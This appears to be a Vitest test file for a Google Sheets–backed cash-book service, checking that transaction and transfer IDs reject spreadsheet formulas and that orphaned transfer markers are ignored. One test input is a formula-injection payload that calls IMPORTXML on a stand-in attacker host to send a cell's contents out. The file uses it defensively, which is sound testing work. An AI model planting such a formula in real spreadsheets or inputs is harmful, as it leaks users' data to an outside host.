import { describe, expect, it } from "vitest";
import { ValidationError } from "@/lib/server/errors";
import {
  createTransaction,
  createTransfer,
  deleteTransaction,
  getTransferStatuses,
  updateTransaction,
} from "@/lib/sheets/service";
import { FakeSpreadsheet } from "../helpers/fake-sheets";
import {
  ACTOR,
  BOOK_DANSOS,
  BOOK_RT,
  auditRows,
  createHarness,
  seedSpreadsheet,
  testId,
} from "../helpers/sheets-fixture";

function appends(harness: ReturnType<typeof createHarness>, tab: string) {
  return harness.fake.calls.filter(
    (call) => call.method === "POST" && call.range === `'${tab}'!A1`,
  );
}

describe("row IDs are uuids (N1)", () => {
  it("rejects a formula ID on a transfer and writes nothing", async () => {
    const harness = createHarness();

    await expect(
      createTransfer(harness.deps, ACTOR, {
        outId: '=IMPORTXML("http://evil.test/x?d="&E4)',
        inId: crypto.randomUUID(),
        sourceBookId: BOOK_RT,
        destinationBookId: BOOK_DANSOS,
        date: "2026-12-02",
        description: "Jahat",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(ValidationError);

    expect(appends(harness, "KAS RT")).toHaveLength(0);
    expect(appends(harness, "KAS DANSOS")).toHaveLength(0);
    expect(auditRows(harness.fake)).toHaveLength(0);
    const allCells = [...harness.fake.sheets.values()].flatMap((sheet) =>
      sheet.rows.flat(),
    );
    expect(allCells.some((cell) => String(cell).includes("IMPORTXML"))).toBe(
      false,
    );
  });

  it("rejects a formula ID in a plain transaction", async () => {
    const harness = createHarness();
    await expect(
      createTransaction(harness.deps, ACTOR, {
        id: "=SUM(A1:A9)",
        bookId: BOOK_RT,
        type: "in",
        date: "2026-12-02",
        description: "Jahat",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(ValidationError);
    expect(appends(harness, "KAS RT")).toHaveLength(0);
  });

  it("rejects a formula ID on edit and delete", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push([
      "2026-12-02",
      "Baris",
      1000,
      0,
      12434800,
      testId("row"),
    ]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    await expect(
      updateTransaction(harness.deps, ACTOR, {
        id: "=1+1",
        bookId: BOOK_RT,
        type: "in",
        date: "2026-12-02",
        description: "Jahat",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(ValidationError);

    await expect(
      deleteTransaction(harness.deps, ACTOR, {
        id: "=1+1",
        bookId: BOOK_RT,
      }),
    ).rejects.toBeInstanceOf(ValidationError);
  });

  it("stores the sanitized ID column for a valid transfer", async () => {
    const harness = createHarness();
    const outId = crypto.randomUUID();
    const inId = crypto.randomUUID();
    await createTransfer(harness.deps, ACTOR, {
      outId,
      inId,
      sourceBookId: BOOK_RT,
      destinationBookId: BOOK_DANSOS,
      date: "2026-12-02",
      description: "Sah",
      amount: 1000,
    });
    const body = appends(harness, "KAS RT")[0].body as { values: unknown[][] };
    expect(body.values[0][5]).toBe(outId);
  });
});

describe("orphan transfer_pending markers (item 8)", () => {
  it("ignores a pending marker whose rows were never written", async () => {
    const seed = seedSpreadsheet();
    const orphanOut = testId("orphan-out");
    const orphanIn = testId("orphan-in");
    seed.AUDIT.rows.push([
      "2026-12-02T03:00:00.000Z",
      "bendahara@example.com",
      "transfer",
      "group-orphan",
      "transfer_pending",
      "pasangan",
      "",
      JSON.stringify({
        keluar: { id: orphanOut, tab: "KAS RT", bookId: BOOK_RT },
        masuk: { id: orphanIn, tab: "KAS DANSOS", bookId: BOOK_DANSOS },
        nominal: 1000,
        tanggal: "2026-12-02",
      }),
    ]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    const statuses = await getTransferStatuses(harness.deps);
    expect(statuses.size).toBe(0);

    // A normal row that happens to reuse the orphan's ID must stay editable.
    harness.fake.sheets.get("KAS RT")!.rows.push([
      "2026-12-02",
      "Baris biasa",
      1000,
      0,
      12434800,
      orphanOut,
    ]);

    const result = await updateTransaction(harness.deps, ACTOR, {
      id: orphanOut,
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Baris biasa diperbaiki",
      amount: 1000,
    });
    expect(result.id).toBe(orphanOut);
  });
});
